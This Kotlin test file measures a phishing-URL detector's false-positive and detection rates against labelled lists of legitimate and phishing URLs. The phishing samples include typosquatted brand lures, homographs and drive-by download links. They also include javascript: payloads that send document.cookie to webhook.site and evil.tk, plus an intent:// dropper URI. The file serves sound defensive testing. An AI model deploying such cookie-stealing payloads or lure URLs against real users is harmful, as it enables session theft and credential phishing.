package com.example

import com.example.detection.DetectionEngine
import com.example.detection.DetectionInput
import com.example.detection.ScanSource
import com.example.detection.Verdict
import kotlinx.serialization.Serializable
import kotlinx.serialization.encodeToString
import kotlinx.serialization.json.Json
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.File

@Serializable
data class EvalCaseRecord(
    val id: Int,
    val expected: String,
    val url: String,
    val category: String,
    val verdict: String,
    val policyAction: String,
    val riskScore: Int,
    val topFindings: List<String>,
)

@Serializable
data class DetectionEvalSummary(
    val totalNormalTested: Int,
    val normalSafeAllowed: Int,
    val normalWronglyFlaggedTotal: Int,
    val normalFlaggedRisky: Int,
    val normalBlocked: Int,
    val falsePositiveRatePct: Double,
    val totalPhishingTested: Int,
    val phishingCaughtTotal: Int,
    val phishingBlocked: Int,
    val phishingFlaggedRisky: Int,
    val phishingMissedSafe: Int,
    val phishingDetectionRatePct: Double,
    val phishingMissRatePct: Double,
    val medianLatencyMs: Long,
    val note: String,
    val wronglyFlaggedNormalExamples: List<EvalCaseRecord>,
    val missedPhishingExamples: List<EvalCaseRecord>,
    val allResults: List<EvalCaseRecord>,
)

class DetectionBatchEvalTest {

    private val json = Json { prettyPrint = true }

    @Test
    fun evaluate105NormalAnd105PhishingUrlsTextOnly() {
        val normalUrls: List<Pair<String, String>> = listOf(
            "reference" to "https://en.wikipedia.org/wiki/QR_code",
            "reference" to "https://en.wikipedia.org/wiki/Transport_Layer_Security",
            "tech_docs" to "https://developer.android.com/training/basics/firstapp",
            "tech_docs" to "https://developer.android.com/privacy-and-security/security-best-practices",
            "tech_docs" to "https://kotlinlang.org/docs/coroutines-overview.html",
            "tech_docs" to "https://docs.python.org/3/library/urllib.parse.html",
            "tech_docs" to "https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS",
            "tech_docs" to "https://github.com/torvalds/linux",
            "tech_docs" to "https://github.com/google/zx",
            "tech_docs" to "https://stackoverflow.com/questions/tagged/kotlin",
            "standards" to "https://www.ietf.org/rfc/rfc3986.txt",
            "standards" to "https://www.w3.org/TR/WCAG22/",
            "standards" to "https://owasp.org/www-project-mobile-top-10/",
            "standards" to "https://csrc.nist.gov/publications/sp",
            "tech_big" to "https://www.google.com/search?q=weather+forecast",
            "tech_big" to "https://accounts.google.com/",
            "tech_big" to "https://www.apple.com/iphone/",
            "tech_big" to "https://support.apple.com/en-us/102561",
            "tech_big" to "https://www.microsoft.com/en-us/security",
            "tech_big" to "https://login.microsoftonline.com/",
            "tech_big" to "https://www.amazon.com/gp/help/customer/display.html",
            "tech_big" to "https://www.amazon.in/deals",
            "tech_big" to "https://www.paypal.com/us/home",
            "tech_big" to "https://www.paypal.com/signin",
            "bank_official" to "https://www.chase.com/personal/checking",
            "bank_official" to "https://www.hdfcbank.com/personal/ways-to-bank",
            "bank_official" to "https://www.icicibank.com/personal-banking",
            "bank_official" to "https://www.onlinesbi.sbi/",
            "crypto_official" to "https://www.coinbase.com/learn",
            "crypto_official" to "https://www.binance.com/en/support",
            "messaging" to "https://www.whatsapp.com/features",
            "infra" to "https://www.cloudflare.com/learning/security/what-is-phishing/",
            "news" to "https://www.bbc.com/news/technology",
            "news" to "https://www.reuters.com/technology/cybersecurity/",
            "news" to "https://apnews.com/hub/science",
            "news" to "https://www.npr.org/sections/technology/",
            "news" to "https://www.theguardian.com/technology",
            "news" to "https://arstechnica.com/security/",
            "gov" to "https://www.usa.gov/agencies",
            "gov" to "https://www.irs.gov/payments",
            "gov" to "https://www.cdc.gov/health-topics.html",
            "gov" to "https://www.nasa.gov/missions/",
            "gov" to "https://www.gov.uk/browse/tax",
            "gov" to "https://www.uidai.gov.in/en/",
            "edu" to "https://www.mit.edu/research/",
            "edu" to "https://www.stanford.edu/academics/",
            "edu" to "https://cs.berkeley.edu/resources",
            "edu" to "https://www.ox.ac.uk/admissions",
            "edu" to "https://www.harvard.edu/programs/",
            "commerce" to "https://www.shopify.com/pricing",
            "commerce" to "https://stripe.com/docs/payments/checkout",
            "commerce" to "https://www.etsy.com/featured",
            "commerce" to "https://www.ebay.com/b/Electronics/bn_7000259124",
            "commerce" to "https://www.target.com/c/groceries",
            "commerce" to "https://www.ikea.com/us/en/cat/lighting-li001/",
            "travel" to "https://www.booking.com/city/gb/london.html",
            "travel" to "https://www.airbnb.com/help",
            "travel" to "https://www.delta.com/us/en/flight-status/overview",
            "travel" to "https://www.marriott.com/default.mi",
            "travel" to "https://www.amtrak.com/stations",
            "media" to "https://www.youtube.com/watch?v=dQw4w9WgXcQ",
            "media" to "https://open.spotify.com/genre/jazz",
            "media" to "https://www.netflix.com/browse",
            "media" to "https://vimeo.com/staffpicks",
            "media" to "https://soundcloud.com/discover",
            "productivity" to "https://www.notion.so/product",
            "productivity" to "https://slack.com/help/categories",
            "productivity" to "https://zoom.us/download",
            "productivity" to "https://trello.com/tour",
            "productivity" to "https://www.dropbox.com/features",
            "productivity" to "https://www.figma.com/community",
            "productivity" to "https://linear.app/features",
            "dev_tools" to "https://crates.io/crates/serde",
            "dev_tools" to "https://pypi.org/project/requests/",
            "dev_tools" to "https://www.npmjs.com/package/typescript",
            "dev_tools" to "https://hub.docker.com/_/postgres",
            "dev_tools" to "https://mvnrepository.com/artifact/com.squareup.okhttp3/okhttp",
            "dev_tools" to "https://gitlab.com/explore/projects",
            "dev_tools" to "https://bitbucket.org/product",
            "health" to "https://www.mayoclinic.org/patient-care-and-health-information",
            "health" to "https://www.webmd.com/a-to-z-guides/common-topics",
            "health" to "https://medlineplus.gov/druginformation.html",
            "transit" to "https://www.tfl.gov.uk/plan-a-journey/",
            "transit" to "https://www.mta.info/maps",
            "transit" to "https://www.bart.gov/schedules",
            "museum" to "https://www.si.edu/visit",
            "museum" to "https://www.louvre.fr/en/visit",
            "museum" to "https://www.britishmuseum.org/visit",
            "normal_login_path" to "https://www.linkedin.com/login",
            "normal_login_path" to "https://discord.com/login",
            "normal_login_path" to "https://store.steampowered.com/login/",
            "normal_login_path" to "https://www.reddit.com/login/",
            "normal_login_path" to "https://portal.university-health.org/patient-login",
            "normal_download_word" to "https://get.videolan.org/vlc/download-windows.html",
            "normal_download_word" to "https://www.mozilla.org/en-US/firefox/download/thanks/",
            "normal_download_word" to "https://code.visualstudio.com/download",
            "normal_modern_host" to "https://abc.xyz/investor/",
            "normal_modern_host" to "https://local-bakery-menu.vercel.app/menu",
            "normal_modern_host" to "https://park-city-events.netlify.app/schedule",
            "normal_modern_host" to "https://myportfolio.github.io/projects",
            "normal_subdomains" to "https://shop.eu.fashion-store.com/catalog/shoes?size=9&color=blue",
            "normal_subdomains" to "https://docs.api.payments-company.io/v2/webhooks",
            "normal_plain_http" to "http://neverssl.com/",
            "normal_qr_restaurant" to "https://toasttab.com/bistro-central/menu",
            "normal_qr_parking" to "https://parkmobile.io/zone/4021",
        )

        val phishingUrls: List<Pair<String, String>> = listOf(
            // 1. Typosquatting & visual brand impersonation
            "typosquat" to "https://paypa1-account-verify.xyz/signin",
            "typosquat" to "https://micros0ft-support-login.top/auth",
            "typosquat" to "https://arnazon-order-refund.click/claim",
            "typosquat" to "https://g00gle-security-alert.tk/verify",
            "typosquat" to "https://app1e-icloud-unlock.ml/confirm",
            "typosquat" to "https://chasse-online-banking.icu/login",
            "typosquat" to "https://binanse-wallet-claim.work/airdrop",
            "typosquat" to "https://coinbace-verify-pin.ga/oauth",
            "typosquat" to "https://whatsap-web-session.cf/link-device",
            "typosquat" to "https://hdfcbank-kyc-update.top/pan-verify",
            "typosquat" to "https://icicibank-reward-claim.xyz/redeem",
            "typosquat" to "https://sbi-yono-unlock.click/kyc",
            "combosquat" to "https://paypal-resolution-center.info/webscr/login",
            "combosquat" to "https://microsoft-365-password-expire.com/update",
            "combosquat" to "https://apple-id-locked-verify.net/account",

            // 2. Subdomain brand spoofing
            "subdomain_spoof" to "https://paypal.com.security-check.xyz/login",
            "subdomain_spoof" to "https://login.microsoft.com.session-renew.top/auth",
            "subdomain_spoof" to "https://apple.icloud.com.findmy-verify.icu/signin",
            "subdomain_spoof" to "https://chase.banking.verify-alerts.click/confirm",
            "subdomain_spoof" to "https://amazon.orders.refund-claim.work/invoice",
            "subdomain_spoof" to "https://accounts.google.com.oauth-token.tk/consent",
            "subdomain_spoof" to "https://hdfcbank.netbanking.kyc-portal.ml/otp",
            "subdomain_spoof" to "https://binance.com.withdraw-confirm.buzz/wallet",
            "subdomain_spoof" to "https://whatsapp.com.backup-restore.monster/pin",
            "subdomain_spoof" to "https://coinbase.pro.security-desk.ga/verify",

            // 3. IDN Homograph / Cyrillic / Punycode
            "homograph" to "https://p\u0430ypal-verify.xyz/login/confirm-pin",
            "homograph" to "https://micros\u043eft-auth.com/signin",
            "homograph" to "https://g\u043e\u043egle-accounts.net/security",
            "homograph" to "https://\u0430pple-id-support.com/unlock",
            "homograph" to "https://ch\u0430se-alerts.org/verify",
            "homograph" to "https://\u0430mazon-prime-billing.net/update",
            "homograph" to "https://bin\u0430nce-rewards.com/claim",
            "homograph" to "https://xn--pypal-4ve.com/login",
            "homograph" to "https://xn--80ak6aa92e.com/signin",
            "homograph" to "https://xn--microsft-11a.org/auth/login",

            // 4. @ Userinfo authority confusion
            "userinfo" to "https://paypal.com@login-verify-session.top/oauth/token?otp=1234",
            "userinfo" to "https://google.com@credential-harvest.xyz/signin",
            "userinfo" to "https://apple.com@device-unlock-now.icu/auth",
            "userinfo" to "https://chase.com@secure-account-fix.click/verify",
            "userinfo" to "https://microsoft.com@o365-sso-portal.work/login",
            "userinfo" to "https://amazon.com@prime-refund-portal.ml/claim",
            "userinfo" to "https://sbi.co.in@yono-kyc-helpdesk.tk/otp",
            "userinfo" to "https://coinbase.com@wallet-sync-confirm.buzz/pin",

            // 5. Raw IP & obfuscated IP hosts
            "raw_ip" to "http://198.51.100.42:8080/login/bank-verify.php",
            "raw_ip" to "http://203.0.113.19/auth/signin.html",
            "raw_ip" to "https://192.0.2.77/secure/wallet/confirm",
            "raw_ip" to "http://45.155.205.88:8443/webmail/login",
            "raw_ip_obf" to "http://0x7f000001/admin/login",
            "raw_ip_obf" to "http://2130706433/verify",

            // 6. Executable / Drive-by Downloads
            "drive_by" to "http://198.51.100.42:8080/update/BankSecurity.apk",
            "drive_by" to "https://parcel-delivery-notice.xyz/files/TrackApp.apk",
            "drive_by" to "https://tax-invoice-viewer.top/docs/Statement.exe",
            "drive_by" to "https://zoom-meeting-patch.click/ClientInstaller.msi",
            "drive_by" to "https://document-fax-scan.icu/Invoice_9921.scr",
            "drive_by" to "https://chrome-security-fix.work/UpdatePatch.bat",

            // 7. Dangerous URI schemes
            "dangerous_scheme" to "javascript:fetch('https://webhook.site/exfil?c='+document.cookie)",
            "dangerous_scheme" to "javascript:document.location='https://evil.tk/grab?'+document.cookie",
            "dangerous_scheme" to "data:text/html,<script>alert(1)</script>",
            "dangerous_scheme" to "intent://scan/#Intent;scheme=https;package=com.evil.dropper;S.browser_fallback_url=https://phish.tk/login;end",

            // 8. Abused ephemeral tunnels & free hosting with lures
            "abused_tunnel" to "https://secure-bank-portal.ngrok-free.app/login/otp",
            "abused_tunnel" to "https://hr-payroll-update.trycloudflare.com/signin",
            "abused_tunnel" to "https://metamask-airdrop-claim.pages.dev/connect-wallet",
            "abused_tunnel" to "https://office365-auth-sync.workers.dev/password",
            "abused_tunnel" to "https://fedex-customs-clearance.vercel.app/pay-fee/login",
            "abused_tunnel" to "https://dhl-express-redelivery.netlify.app/verify-card",
            "abused_tunnel" to "https://irs-tax-refund-check.web.app/claim-form",
            "abused_tunnel" to "https://citibank-alert-desk.firebaseapp.com/confirm",
            "abused_tunnel" to "https://my-router-admin.duckdns.org/auth/login.php",
            "abused_tunnel" to "https://webmail-quota-fix.blogspot.com/verify",

            // 9. URL shorteners & open redirects
            "shortener" to "https://bit.ly/3xVerifyParcel82",
            "shortener" to "https://tinyurl.com/urgent-bank-kyc",
            "shortener" to "https://t.co/freeCryptoClaim99",
            "shortener" to "https://is.gd/resetOtpNow",
            "open_redirect" to "https://news-portal.org/out?redirect=https://evil-login.tk/steal",
            "open_redirect" to "https://shop-site.net/auth?next=https://credential-grab.xyz/signin",
            "open_redirect" to "https://events.edu/jump?url=//phish-mirror.top/login",

            // 10. Known exfil endpoints & phishing kit paths
            "exfil" to "https://api.telegram.org/bot123456:ABC/sendMessage?chat_id=999",
            "exfil" to "https://discord.com/api/webhooks/111222/abcdef",
            "kit_path" to "https://compromised-shop.com/wp-includes/secure-login.php",
            "kit_path" to "https://mail-portal-help.net/owa/auth/logon.php",

            // 11. Generic non-protected-brand phishing URLs (realistic test for misses!)
            "generic_high_tld" to "https://parcel-customs-fee.click/pay-now",
            "generic_high_tld" to "https://payroll-hr-bonus.work/login.php",
            "generic_high_tld" to "https://tax-refund-claim.icu/verify",
            "generic_high_tld" to "https://hr-benefits-update.monster/password",
            "generic_high_tld" to "https://parking-ticket-fine.loan/confirm-card",
            "generic_high_tld" to "https://utility-disconnect-notice.top/urgent-pay",
            "generic_high_tld" to "https://courier-missed-delivery.xyz/schedule",
            "generic_high_tld" to "https://toll-road-unpaid-fee.support/invoice",
            "generic_com_brand" to "https://netflix-billing-hold.com/update-payment",
            "generic_com_brand" to "https://dhl-parcel-customs-hold.com/track-pay",
            "generic_com_brand" to "https://fedex-delivery-reschedule.net/confirm",
            "generic_com_brand" to "https://usps-address-missing.org/redelivery",
            "generic_com_brand" to "https://irs-stimulus-rebate.org/claim-tax",
            "generic_com_brand" to "https://linkedin-profile-suspended.net/appeal",
            "generic_com_brand" to "https://instagram-copyright-notice.com/verify-badge",
            "generic_com_brand" to "https://facebook-security-check-2fa.net/login",
            "generic_com_brand" to "https://dropbox-shared-document.com/view-file",
            "generic_com_brand" to "https://docusign-invoice-ready.net/sign",
            "generic_com_brand" to "https://wells-fargo-card-locked.com/unlock",
            "generic_com_brand" to "https://bankofamerica-fraud-alert.net/confirm",
            "generic_lure" to "https://e-challan-traffic-fine-pay.com/citizen-portal",
            "generic_lure" to "https://electricity-bill-overdue.info/quickpay",
            "generic_lure" to "https://sso-corporate-vpn-renew.com/portal",
            "generic_lure" to "https://helpdesk-ticket-99182.com/reset-password",
            "http_phish" to "http://secure-webmail-upgrade.com/auth/login",
            "deep_sub_phish" to "https://login.secure.account.verify.session-portal.com/auth",
            "high_entropy_dga" to "https://x9k2m7q4p8z1v3b6n.com/login",
        )

        assertTrue("Need >= 100 normal URLs", normalUrls.size >= 100)
        assertTrue("Need >= 100 phishing URLs", phishingUrls.size >= 100)

        val allRecords = mutableListOf<EvalCaseRecord>()
        val latencies = mutableListOf<Long>()
        var nextId = 1

        for ((cat, url) in normalUrls) {
            val res = DetectionEngine.analyze(DetectionInput(rawPayload = url, source = ScanSource.PASTE))
            latencies.add(res.analysisLatencyMs)
            allRecords.add(
                EvalCaseRecord(
                    id = nextId++,
                    expected = "NORMAL",
                    url = res.parsed.defangedDisplay,
                    category = cat,
                    verdict = res.verdict.name,
                    policyAction = res.policyAction.name,
                    riskScore = res.riskScore,
                    topFindings = res.findings.filter { it.score > 0.0 }.take(3).map { "${it.id}:${it.title}" },
                )
            )
        }

        for ((cat, url) in phishingUrls) {
            val res = DetectionEngine.analyze(DetectionInput(rawPayload = url, source = ScanSource.CAMERA))
            latencies.add(res.analysisLatencyMs)
            allRecords.add(
                EvalCaseRecord(
                    id = nextId++,
                    expected = "PHISHING",
                    url = res.parsed.defangedDisplay,
                    category = cat,
                    verdict = res.verdict.name,
                    policyAction = res.policyAction.name,
                    riskScore = res.riskScore,
                    topFindings = res.findings.filter { it.score > 0.0 }.take(3).map { "${it.id}:${it.title}" },
                )
            )
        }

        val normalRes = allRecords.filter { it.expected == "NORMAL" }
        val phishRes = allRecords.filter { it.expected == "PHISHING" }

        val wronglyFlaggedNormal = normalRes.filter { it.verdict != Verdict.SAFE.name }
        val normalRisky = wronglyFlaggedNormal.count { it.verdict == Verdict.RISKY.name }
        val normalBlocked = wronglyFlaggedNormal.count { it.verdict == Verdict.HIGHLY_MALICIOUS.name }

        val missedPhishing = phishRes.filter { it.verdict == Verdict.SAFE.name }
        val phishBlocked = phishRes.count { it.verdict == Verdict.HIGHLY_MALICIOUS.name }
        val phishRisky = phishRes.count { it.verdict == Verdict.RISKY.name }
        val phishCaught = phishBlocked + phishRisky

        val sortedLat = latencies.sorted()
        val medianLat = sortedLat[sortedLat.size / 2]

        val summary = DetectionEvalSummary(
            totalNormalTested = normalRes.size,
            normalSafeAllowed = normalRes.size - wronglyFlaggedNormal.size,
            normalWronglyFlaggedTotal = wronglyFlaggedNormal.size,
            normalFlaggedRisky = normalRisky,
            normalBlocked = normalBlocked,
            falsePositiveRatePct = ((wronglyFlaggedNormal.size * 1000.0) / normalRes.size).toInt() / 10.0,
            totalPhishingTested = phishRes.size,
            phishingCaughtTotal = phishCaught,
            phishingBlocked = phishBlocked,
            phishingFlaggedRisky = phishRisky,
            phishingMissedSafe = missedPhishing.size,
            phishingDetectionRatePct = ((phishCaught * 1000.0) / phishRes.size).toInt() / 10.0,
            phishingMissRatePct = ((missedPhishing.size * 1000.0) / phishRes.size).toInt() / 10.0,
            medianLatencyMs = medianLat,
            note = "Text-only offline evaluation of DetectionEngine with default PolicySettings and empty allow/block lists. No URLs were opened.",
            wronglyFlaggedNormalExamples = wronglyFlaggedNormal,
            missedPhishingExamples = missedPhishing,
            allResults = allRecords,
        )

        val outFile = File(".").absoluteFile.let { cur ->
            val root = if (cur.name == "app") cur.parentFile else cur
            File(root, "detection_eval.json")
        }
        outFile.writeText(json.encodeToString(summary))
        assertTrue(outFile.exists())
    }
}
